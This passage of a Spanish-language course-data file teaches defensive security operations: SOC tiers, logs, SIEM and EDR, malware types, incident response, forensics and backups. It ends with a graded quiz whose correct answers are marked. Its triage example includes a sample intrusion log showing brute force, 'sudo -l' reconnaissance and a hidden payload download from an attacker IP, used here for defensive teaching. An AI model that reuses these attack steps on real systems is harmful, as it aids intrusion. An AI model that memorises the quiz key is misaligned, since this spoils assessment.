<tr><td><b>Nivel 3</b> (caza y especialistas)</td><td>Busca amenazas que no generaron alertas, analiza malware, mejora las detecciones</td></tr></table>
<p>Dos números miden a un SOC: el <b>tiempo medio de detección</b> (MTTD) y el <b>tiempo medio de respuesta</b> (MTTR). El enemigo diario es la <b>fatiga de alertas</b>: si un sistema genera miles de alertas inútiles, la importante se pierde entre ellas. Por eso afinar las reglas es tan importante como tenerlas.</p>

<h3 class="prof">Los registros: la evidencia de todo</h3>
<p>Sin registros (<i>logs</i>) no hay detección ni investigación. Los que más se consultan:</p>
<table class="t"><tr><th>Fuente</th><th>Qué revela</th></tr>
<tr><td>Inicios de sesión (Linux <code>/var/log/auth.log</code>, eventos de Windows 4624 y 4625)</td><td>Quién entró, quién falló, desde dónde y cuándo</td></tr>
<tr><td>Firewall y proxy</td><td>Conexiones permitidas y bloqueadas, sitios visitados</td></tr>
<tr><td>DNS</td><td>Dominios consultados: un equipo infectado suele consultar dominios raros</td></tr>
<tr><td>Servidor web</td><td>Peticiones, códigos de respuesta, intentos de inyección</td></tr>
<tr><td>Equipos (EDR)</td><td>Procesos creados, archivos modificados, conexiones de cada programa</td></tr>
<tr><td>Correo</td><td>Remitentes, adjuntos y enlaces de los mensajes</td></tr></table>
<p>Para que sirvan deben estar <b>centralizados</b> (fuera del equipo que podría ser atacado, para que el intruso no los borre), con la <b>hora sincronizada</b> por NTP (si cada equipo tiene una hora distinta, reconstruir la historia es imposible) y guardados el tiempo suficiente.</p>
<details class="pensar"><summary>🤔 Piensa: en el registro de un servidor ves 300 inicios fallidos para distintos usuarios desde la misma IP en 2 minutos, y luego un inicio exitoso de «maria» desde esa IP. ¿Qué pasó?</summary>
<p>Un ataque de fuerza bruta o de password spraying que <b>tuvo éxito</b> con la cuenta de María. Es un incidente: hay que bloquear la IP, deshabilitar o cambiar la contraseña de esa cuenta, cerrar sus sesiones, revisar qué hizo desde ese momento y activar MFA. El inicio exitoso después de muchos fallos es una de las reglas de detección más clásicas.</p></details>
<div class="lab-box"><b>🧪 En el laboratorio:</b> en el <i>Reto de banderas</i> hay un <code>/var/log/auth.log</code> de 400 líneas. Usa <code>grep</code>, <code>head</code> y <code>wc -l</code> para recorrerlo como lo haría un analista de nivel 1.</div>

<h3 class="prof">SIEM, EDR y compañía</h3>
<ul>
<li><b>SIEM</b>: reúne los registros de toda la organización en un solo lugar, los correlaciona y dispara alertas con reglas («más de 20 fallos seguidos de un éxito»). Es la herramienta central del SOC.</li>
<li><b>EDR</b>: un agente en cada computadora que vigila el comportamiento (procesos, memoria, conexiones) en lugar de solo buscar firmas, y permite aislar un equipo de la red con un clic. Si cubre también red, nube y correo se habla de <b>XDR</b>.</li>
<li><b>SOAR</b>: automatiza respuestas repetitivas, por ejemplo, ante un correo reportado, extraer los enlaces, comprobar su reputación y borrar el mensaje de todos los buzones.</li>
<li><b>Inteligencia de amenazas</b>: listas de <b>indicadores de compromiso</b> (IoC): IP, dominios y hashes de archivos maliciosos conocidos.</li>
</ul>

<h3 class="prof">Malware: los tipos que hay que reconocer</h3>
<table class="t"><tr><th>Tipo</th><th>Qué hace</th></tr>
<tr><td>Virus</td><td>Se pega a otros archivos y necesita que alguien los ejecute</td></tr>
<tr><td>Gusano</td><td>Se propaga solo por la red aprovechando fallos</td></tr>
<tr><td>Troyano</td><td>Parece un programa útil pero esconde otra función</td></tr>
<tr><td>Ransomware</td><td>Cifra los archivos y pide un rescate; hoy también roba los datos</td></tr>
<tr><td>Spyware e infostealers</td><td>Roban contraseñas guardadas, cookies de sesión y datos</td></tr>
<tr><td>RAT o puerta trasera</td><td>Da control remoto al atacante</td></tr>
<tr><td>Rootkit</td><td>Se esconde en lo profundo del sistema para no ser detectado</td></tr>
<tr><td>Botnet</td><td>Red de equipos infectados que obedecen a un servidor de mando y control</td></tr></table>
<p>El <b>phishing</b> sigue siendo la puerta de entrada número uno. Señales de un correo sospechoso: urgencia o amenaza («su cuenta se cerrará hoy»), un remitente que no coincide con el dominio real, enlaces cuyo destino real es otro dominio, adjuntos inesperados (sobre todo comprimidos, documentos con macros o accesos directos) y pedidos de credenciales o pagos. La defensa combina filtros de correo, autenticación del dominio remitente (SPF, DKIM y DMARC), MFA resistente al phishing y personas entrenadas que <b>reportan</b> en lugar de borrar.</p>

<h3 class="prof">El ciclo de respuesta a incidentes</h3>
<p>Las guías más usadas (NIST SP 800-61) describen un ciclo:</p>
<ol>
<li><b>Preparación</b>: plan escrito, roles, contactos, respaldos probados, herramientas listas. Se hace antes, no durante.</li>
<li><b>Detección y análisis</b>: confirmar que es un incidente real, entender qué pasó y qué tan grande es.</li>
<li><b>Contención</b>: detener el daño sin destruir la evidencia. Aislar el equipo de la red, deshabilitar la cuenta comprometida, bloquear la IP o el dominio.</li>
<li><b>Erradicación</b>: quitar al intruso y la causa: el malware, las cuentas creadas, la vulnerabilidad que usó.</li>
<li><b>Recuperación</b>: volver a operar desde un estado limpio (restaurar respaldos, reinstalar), vigilando de cerca.</li>
<li><b>Lecciones aprendidas</b>: una reunión sin buscar culpables. Qué falló, qué funcionó y qué se cambia.</li>
</ol>
<details class="pensar"><summary>🤔 Piensa: un equipo tiene ransomware activo. ¿Lo apagas de inmediato o lo desconectas de la red?</summary>
<p>Lo prioritario es <b>desconectarlo de la red</b> (cable y Wi-Fi) o aislarlo con el EDR, para que no cifre recursos compartidos ni se propague. Apagarlo de golpe borra la memoria RAM, donde puede estar la clave de cifrado o evidencia valiosa. Si el cifrado avanza rápido sobre datos críticos, apagar puede ser la opción menos mala: se decide según el plan de respuesta.</p></details>

<h3 class="prof">Forense en una página</h3>
<ul>
<li><b>Orden de volatilidad</b>: recoger primero lo que desaparece antes: memoria RAM, conexiones activas y procesos, luego el disco, luego los registros remotos y respaldos.</li>
<li><b>Cadena de custodia</b>: anotar quién tomó cada evidencia, cuándo y dónde estuvo guardada, para que sirva en un proceso legal.</li>
<li><b>Integridad</b>: calcular el hash (SHA-256) de cada imagen de disco al copiarla y trabajar sobre copias, nunca sobre el original.</li>
<li><b>Línea de tiempo</b>: ordenar los eventos de todas las fuentes por hora para contar la historia del ataque.</li>
</ul>

<h3 class="prof">Respaldos: la última línea de defensa</h3>
<p>La regla <b>3-2-1</b>: <b>3</b> copias de los datos, en <b>2</b> tipos de soporte distintos, con <b>1</b> copia fuera del sitio. Hoy se le agrega una copia <b>inmutable o desconectada</b> que el ransomware no pueda alcanzar, y algo que se olvida mucho: <b>probar la restauración</b>. Un respaldo que nunca se restauró es una esperanza, no un respaldo.</p>

<h3 class="prof">Cómo empezar en el equipo azul</h3>
<ol>
<li>Dominar la base: redes (este curso), Linux y Windows, y algo de programación o scripts.</li>
<li>Montar un pequeño laboratorio: una máquina virtual que envíe sus registros a un SIEM gratuito, y practicar detectar tus propios ataques simulados.</li>
<li>Practicar análisis de registros, capturas de tráfico y correos de phishing en retos de categoría forense o defensiva.</li>
<li>Documentar lo que haces en un portafolio: informes de incidentes simulados, reglas de detección que escribiste, guías.</li>
<li>Más adelante, una certificación de entrada en seguridad suma, pero la práctica demostrable pesa igual o más.</li>
</ol>
<div class="recuerda"><b>📌 Recuerda</b><ul><li>El SOC trabaja por niveles; MTTD y MTTR miden su rapidez.</li><li>Registros centralizados, con hora sincronizada y guardados el tiempo suficiente.</li><li>SIEM correlaciona registros; EDR vigila y aísla equipos.</li><li>Respuesta: preparación, detección, contención, erradicación, recuperación y lecciones.</li><li>Respaldos 3-2-1, uno inmutable y restauraciones probadas.</li></ul></div>`,
    formulas: [["Tiempos del SOC", "MTTD = Σ(detección − inicio) ÷ n · MTTR = Σ(contención − detección) ÷ n"], ["Regla de respaldos", "3 copias · 2 soportes · 1 fuera del sitio (+1 inmutable, 0 errores al restaurar)"], ["Tasa de falsos positivos", "FP% = falsos positivos ÷ alertas totales × 100"]],
    ejemplo: `<p><b>Triaje de una alerta del SIEM: «inicio de sesión exitoso tras múltiples fallos».</b></p>
<pre>08:41:02  Failed password for admin    from 203.0.113.45
08:41:03  Failed password for soporte  from 203.0.113.45
… (296 líneas iguales con otros usuarios)
08:43:10  Accepted password for maria  from 203.0.113.45
08:44:55  maria: sudo -l
08:45:30  maria: descarga de /tmp/.x desde 203.0.113.45</pre>
<ol><li><b>¿Es real?</b> Sí: 298 fallos y luego un éxito desde la misma IP externa, seguido de reconocimiento (<code>sudo -l</code>) y la descarga de un archivo oculto.</li>
<li><b>Contención</b>: bloquear 203.0.113.45 en el firewall, deshabilitar la cuenta maria y cerrar sus sesiones, aislar el servidor con el EDR.</li>
<li><b>Análisis</b>: calcular el hash de <code>/tmp/.x</code> y buscarlo en la inteligencia de amenazas; revisar qué más hizo la cuenta.</li>
<li><b>Erradicación y recuperación</b>: quitar el archivo y cualquier persistencia, nueva contraseña, MFA obligatorio en SSH o solo llaves.</li>
<li><b>Lección</b>: el servidor aceptaba contraseñas por SSH desde Internet.</li></ol>`,
    error: "Borrar el malware y reinstalar de inmediato sin investigar: se pierde la evidencia, no se sabe por dónde entró el atacante y vuelve a entrar por el mismo lugar.",
    quiz: [
      { q: "¿Qué hace un analista de SOC de nivel 1?", o: ["Revisa las alertas, descarta falsos positivos y escala lo real", "Escribe el código del SIEM", "Hace pentests", "Diseña la red"], a: 0, d: 1, e: "Es la puerta de entrada más común al equipo azul." },
      { q: "¿Qué tipo de malware cifra los archivos y pide un rescate?", o: ["Ransomware", "Gusano", "Rootkit", "Spyware"], a: 0, d: 1, e: "Hoy suele además robar los datos para extorsionar dos veces." },
      { q: "¿Cuál es la función principal de un SIEM?", o: ["Reunir y correlacionar registros de toda la organización y generar alertas", "Cifrar los discos", "Bloquear correos", "Escanear puertos"], a: 0, d: 1, e: "Es la herramienta central del SOC." },
      { q: "¿Qué dice la regla de respaldos 3-2-1?", o: ["3 copias, en 2 tipos de soporte, 1 fuera del sitio", "3 respaldos al día, 2 a la semana, 1 al mes", "3 discos, 2 servidores, 1 nube", "3 personas, 2 contraseñas, 1 llave"], a: 0, d: 2, e: "Hoy se le suma una copia inmutable o desconectada." },
      { q: "¿Qué fase de la respuesta a incidentes busca detener el daño sin destruir la evidencia?", o: ["Contención", "Preparación", "Erradicación", "Lecciones aprendidas"], a: 0, d: 2, e: "Por ejemplo, aislar el equipo de la red." },
      { q: "¿Por qué es importante sincronizar la hora de todos los equipos con NTP?", o: ["Para poder ordenar los eventos de distintas fuentes en una línea de tiempo", "Para que los certificados funcionen más rápido", "Para ahorrar energía", "Para que el firewall bloquee por horario"], a: 0, d: 2, e: "Sin la misma hora, la historia del ataque no cuadra." },
      { q: "Según el orden de volatilidad, ¿qué se recoge primero?", o: ["La memoria RAM y las conexiones activas", "El disco duro", "Los respaldos", "Los registros del SIEM"], a: 0, d: 3, e: "Desaparece al apagar el equipo." },
      { q: "¿Qué es un indicador de compromiso (IoC)?", o: ["Un dato técnico asociado a una amenaza, como una IP, un dominio o un hash", "Un informe de auditoría", "Una contraseña filtrada", "Un tipo de firewall"], a: 0, d: 3, e: "Se cargan en el SIEM y el EDR para detectar." },
      { q: "¿Por qué es arriesgado apagar de golpe un equipo comprometido?", o: ["Se pierde la memoria RAM, donde puede haber evidencia o claves", "Se daña el disco", "El atacante se entera", "No se puede volver a encender"], a: 0, d: 4, e: "Normalmente se aísla de la red primero." },
    ],
  },
];
